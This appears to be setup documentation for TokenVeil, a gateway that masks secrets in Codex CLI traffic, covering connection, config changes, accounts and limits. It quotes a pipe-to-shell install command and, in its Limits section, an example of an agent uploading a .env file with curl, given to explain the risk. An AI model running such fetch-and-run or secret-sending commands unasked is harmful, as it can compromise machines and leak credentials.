# Codex

Codex works as before. TokenVeil replaces sensitive values in everything it sends to the model, and puts them back in what it receives.

## Connect

**At work**, there is nothing to install. Open TokenVeil, then Settings, Claude Code and Codex: create a key, and paste the command of the page in a terminal.

```sh
curl -fsSL https://tokenveil.example.com/connect/codex.sh | sh      # macOS, Linux
irm https://tokenveil.example.com/connect/codex.ps1 | iex           # Windows, in PowerShell
```

The script asks for the key without showing it, checks it with your server, and only then changes your settings. You need no OpenAI account: your company's contract is used. To read it first, open its address in a browser. Ask a question in Codex: it appears in Settings, Activity.

The page also gives the command that puts everything back, `disconnect` instead of `connect` in the address. Your settings return exactly as they were. If you edited them in the meantime, your edits stay.

**On your own machine, without a server**, with your own OpenAI account. This is the only case that needs the `tokenveil` program: something must replace the sensitive values, and no server does it for you.

```sh
codex login                # if you are not signed in yet
tokenveil gateway          # leave it running
tokenveil setup codex
```

Then check, and use `codex` as usual:

```sh
tokenveil status           # Codex: protected by ...
```

`tokenveil uninstall codex` undoes it in the same way.

With your own account, run the setup again after you switch between a ChatGPT login and an API key: the address is not the same.

## What the setup changes

Only `~/.codex/config.toml`, or the one in `CODEX_HOME`. Your comments and other settings stay. Files written next to it, readable by you only: at work `tokenveil.key`, and your original settings in `tokenveil-before` and `tokenveil-written` (script) or `tokenveil-backup.json` (program). `tokenveil setup --dry-run` lists every change with its reason.

| Setting | Why |
|---|---|
| `model_provider` and `[model_providers.tokenveil]` | model calls go to TokenVeil |
| `auth.command` (company) | sends your TokenVeil key. Any other login on the machine is ignored |
| `requires_openai_auth`, `http_headers` (personal) | your own login, plus your TokenVeil key. `config.toml` then holds the key and becomes readable by you only: do not commit it |
| `analytics.enabled`, `feedback.enabled` off | these go straight to OpenAI, feedback with real content |

Tested with Codex 0.142.0 and 0.179.0 on Linux, in the terminal. On Windows, the script was run with PowerShell 7 on Linux only, and no client was started there. Nothing was run on macOS. The IDE extension and the desktop application were not tested.

## Accounts

| Account | Supported |
|---|---|
| Company contract | Yes, the normal path at work |
| Your own OpenAI API key | Yes: local gateway, or through the server if your administrator allows it: the script then asks who pays |
| Your ChatGPT plan | Works, with the same conditions. Read below |

**ChatGPT plans.** You sign in with Codex's own login. TokenVeil forwards that credential to OpenAI only, and never stores it. OpenAI documents [this route for company gateways](https://learn.chatgpt.com/docs/enterprise/connect-to-a-gateway): the gateway must send calls to `https://chatgpt.com/backend-api/codex` and forward the developer's credential. The page is written for workplaces; it says nothing on personal plans. This is our reading on 2026-12-18, not legal advice.

If your administrator does not allow personal accounts, Codex shows the reason and nothing is sent.

## Limits

- **Credentials stay masked in commands.** A password or key is put back when Codex edits a file, not in shell commands or MCP calls, so that a hostile text cannot make Codex send it away. A shell command that contains one is blocked, with the reason. It should read the value from a file or a variable instead.
- **Recent versions cannot patch a line that holds a credential.** Codex 0.163 and 0.179 send their patches inside a program, and TokenVeil puts no credential back in a program. The edit is refused before anything runs, your file stays as it was, and the reason is shown in the terminal. Codex can patch the other lines, or use a command that reads the value from the file. Otherwise, change that line yourself.
- **Commands still run on your machine.** An agent tricked into running `curl -d @.env https://...` sends the real file, and TokenVeil does not see it. Keep Codex's sandbox on, or use [lockdown](lockdown.md).
- **`-c` and profiles can leave TokenVeil.** `codex -c model_provider=...` or a profile with another provider goes elsewhere. `tokenveil status` finds profiles; only [managed settings](lockdown.md) prevent both. A repository cannot change the provider.
- **Web search** runs at OpenAI, with the query after masking.
- **Local history is not masked.** `~/.codex/sessions` holds real values, as before.
- Codex still downloads its plugin list from `chatgpt.com` and `github.com`, with your ChatGPT login if there is one. We found no project content in it.
- When the gateway is stopped, Codex reports an error after about 30 seconds. It never goes to OpenAI directly.
